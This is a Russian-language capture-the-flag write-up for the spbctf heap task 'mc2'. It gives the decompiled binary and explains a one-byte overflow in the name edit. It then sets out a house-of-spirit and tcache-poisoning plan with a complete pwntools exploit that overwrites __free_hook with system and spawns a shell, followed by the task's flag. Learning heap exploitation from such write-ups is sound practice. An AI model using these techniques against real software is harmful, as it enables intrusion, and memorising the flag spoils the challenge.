https://pwn.spbctf.ru/tasks/pwn11_mc2
Описание:
this one a bit more challenging
`nc 109.233.56.90 11806`
**[mc2.elf](https://pwn.spbctf.ru/files/advhp/mc2/mc2.elf)**

Декомпиляция:
``` C
void __fastcall main(int argc, const char **argv, const char **envp)
{
  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 2, 0);
  setvbuf(stderr, nullptr, 2, 0);
  alarm(0xAu);
  system("md5sum /lib/x86_64-linux-gnu/libc.so.6  && ls -l /lib/x86_64-linux-gnu/libc.so.6 && cat /etc/lsb-release");
  logic();
}

void logic()
{
  int choice; // [rsp+0h] [rbp-10h] BYREF
  int v1; // [rsp+4h] [rbp-Ch]
  unsigned __int64 canary; // [rsp+8h] [rbp-8h]

  canary = __readfsqword(0x28u);
  printf("This should help you to get libc base: %p\n", &printf);
  while ( 1 )
  {
    while ( 1 )
    {
      while ( 1 )
      {
        while ( 1 )
        {
          puts("Choose:\n\t1 - add item to list\n\t2 - print name\n\t3 - edit name\n\t4 - delete first elem of list");
          choice = 12;
          v1 = __isoc99_scanf("%d", &choice);
          getchar();
          if ( choice != 1 )
            break;
          allocate();
        }
        if ( choice != 2 )
          break;
        print();
      }
      if ( choice != 3 )
        break;
      edit();
    }
    if ( choice != 4 )
      break;
    delete();
  }
  puts("What?");
}

void allocate()
{
  char *chunk; // [rsp+8h] [rbp-8h]

  chunk = malloc(0x48u);
  *chunk = 0;
  puts("Enter data:");
  read_n(chunk + 8, 0x40);
  if ( HEAD )
    *chunk = HEAD;
  HEAD = chunk;
}

void print()
{
  printf("Your name: %s\n", name);
}

void delete()
{
  void *ptr; // [rsp+8h] [rbp-8h]

  if ( HEAD )
  {
    ptr = HEAD;
    HEAD = *HEAD;
    free(ptr);
  }
}
```

Уязвимость: в `edit` есть out-of-band на 1 байт, что позволяет изменить адрес фактического нахождения адреса в чанке, и освободить его, нарушив структуру кучи.

Необходимо применить атаку house of spirit.

Подготовка перед атакой:
1. Прочитать md5 хэш libc;
2. Найти версию этой libc через libcdb в pwntools;
3. Найди в libc офсеты `printf`, `__free_hook`, `system`.

Задача: вызвать в функции `free(a);` функцию `system("/bin/sh")`

Шаги атаки:
1. Прочитать адрес libc;
2. Создать фейковый чанк внутри первого item'а;
3. Выделить дополнительно два чанка и освободить их, чтобы подготовить tcache;
4. Через out-of-band в изменении имен переписать адрес чанка на фейковый и освободить его;
5. Когда будет выделен следующей чанк об будет находиться на месте фейковго, что позволит переписать адрес следующего чанка в tcache на `__free_hook`;
6. Получение шела через освобождение чанка, где лежит `/bin/sh`.

Эксплоит:
``` python
def read_menu(io):
    io.recvuntil(b'4 -')
    io.recvline()

def add_item(io, data):
    read_menu(io)
    io.sendline(b'1')
    io.recvline()
    io.send(data)

def edit_name(io, name):
    read_menu(io)
    io.sendline(b'3')
    io.recvline()
    io.sendline(name)

def delete_item(io):
    read_menu(io)
    io.sendline(b'4')

printf_offset = 0x0000000000064e10
__free_hook_offset = 0x00000000001eeb28
system_offset = 0x0000000000055410

io = start()

# Leak libc base
io.recvuntil(b'base: ')
printf = int(io.recvline()[:-1], 16)

libc_base = printf - printf_offset
__free_hook = libc_base + __free_hook_offset
system = libc_base + system_offset
print('[+] libc base: ', hex(libc_base))
print('[+] __free_hook: ', hex(__free_hook))
print('[+] system: ', hex(system))

# Создание фейк чанка
payload = flat({
    0x20: p64(0x51)
}, filler=b'\x00', length=0x40)
add_item(io, payload) # фейк чанк

# Формирование tcache
add_item(io, b'goida1\n')
add_item(io, b'goida2\n')
delete_item(io)
delete_item(io)

# Подмена адреса освобождения, чтобы освободить фейковый чанк
payload = b'A' * 128 + b'\xd0'
edit_name(io, payload)
delete_item(io)

# Подменяем адрес следующего чанка в tcache на __free_hook
payload = flat({
    0x10: p64(0x51),
    0x18: p64(__free_hook-8)
}, filler=b'\x00', length=0x40)
add_item(io, payload)

# Замена __free_hook на system
add_item(io, b'goida3\n')
payload = flat({0: p64(system)}, length=0x40)
add_item(io, payload)

# Получение шела
payload = flat({
    0x10: p64(0x51),
    0x18: b'/bin/sh'
}, filler=b'\x00', length=0x40)
add_item(io, payload)

payload = b'A' * 128 + b'\xb0'
edit_name(io, payload)
delete_item(io)

io.interactive()
```

Запуск:
![[Pasted image 20261219165342.png]]

Ответ: `spbctf{UCtIKC7NSj7l9zcHomQS1fBA}`